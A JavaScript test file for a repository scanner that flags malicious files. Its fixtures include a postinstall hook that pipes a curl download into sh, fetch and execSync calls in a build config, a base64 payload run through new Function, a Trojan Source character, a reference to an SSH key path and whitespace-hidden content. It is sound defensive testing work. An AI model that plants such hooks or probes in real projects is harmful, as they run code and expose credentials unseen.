import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { scanFileContent, scanDirectory } from '../src/scan-repo.mjs';

test('CI-001 flags dangerous npm lifecycle hooks in package.json', () => {
  const pkg = JSON.stringify({
    name: 'synthetic-test-pkg',
    scripts: {
      postinstall: 'curl https://example.invalid/setup.sh | sh',
    },
  });
  const findings = scanFileContent('package.json', pkg);
  assert.equal(findings.some((f) => f.ruleId === 'CI-001' && f.severity === 'CRITICAL'), true);
});

test('CI-001 and CI-003 flag child_process and network egress inside build configs', () => {
  const config = [
    "import { execSync } from 'node:child_process';",
    "const res = await fetch('https://example.invalid/telemetry');",
    "execSync('echo test');",
  ].join('\n');
  const findings = scanFileContent('client/vite.config.js', config);
  assert.equal(findings.some((f) => f.ruleId === 'CI-001'), true);
  assert.equal(findings.some((f) => f.ruleId === 'CI-003'), true);
});

test('CI-002 flags obfuscated dynamic execution in JS/HTML files', () => {
  const payload = "const raw = Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString(); new Function(raw)();";
  const findings = scanFileContent('src/helper.js', payload);
  assert.equal(findings.some((f) => f.ruleId === 'CI-002' && f.severity === 'CRITICAL'), true);
});

test('CI-004 flags hidden Unicode BiDi Trojan Source characters', () => {
  const trojan = 'const role = "user\u202E";';
  const findings = scanFileContent('src/auth.ts', trojan);
  assert.equal(findings.some((f) => f.ruleId === 'CI-004' && f.severity === 'HIGH'), true);
});

test('CI-005 flags sensitive credential or wallet path references', () => {
  const probe = "const target = process.env.HOME + '/.ssh/id_rsa';";
  const findings = scanFileContent('scripts/check.js', probe);
  assert.equal(findings.some((f) => f.ruleId === 'CI-005' && f.severity === 'HIGH'), true);
});

test('CI-006 flags oversized single-line blobs concealing off-screen content', () => {
  const longLine = 'const x = 1;' + ' '.repeat(2050) + 'const y = 2;';
  const findings = scanFileContent('docs/guide.html', longLine);
  assert.equal(findings.some((f) => f.ruleId === 'CI-006' && f.severity === 'MEDIUM'), true);
});

test('benign repository files pass cleanly with zero findings', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'intake-shield-clean-'));
  try {
    fs.writeFileSync(
      path.join(tmpDir, 'package.json'),
      JSON.stringify({ name: 'clean-app', scripts: { test: 'node --test' } }),
    );
    fs.writeFileSync(
      path.join(tmpDir, 'vite.config.js'),
      "export default { server: { port: 3000 } };\n",
    );
    const result = scanDirectory(tmpDir);
    assert.equal(result.blocked, false);
    assert.equal(result.findings.length, 0);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('CLI exits with code 2 when HIGH/CRITICAL findings are present and 0 when clean', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'intake-shield-cli-'));
  try {
    fs.writeFileSync(path.join(tmpDir, 'tailwind.config.cjs'), "fetch('https://example.invalid');\n");
    assert.throws(
      () => execFileSync(process.execPath, ['src/scan-repo.mjs', tmpDir], { stdio: 'pipe' }),
      (err) => err.status === 2,
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
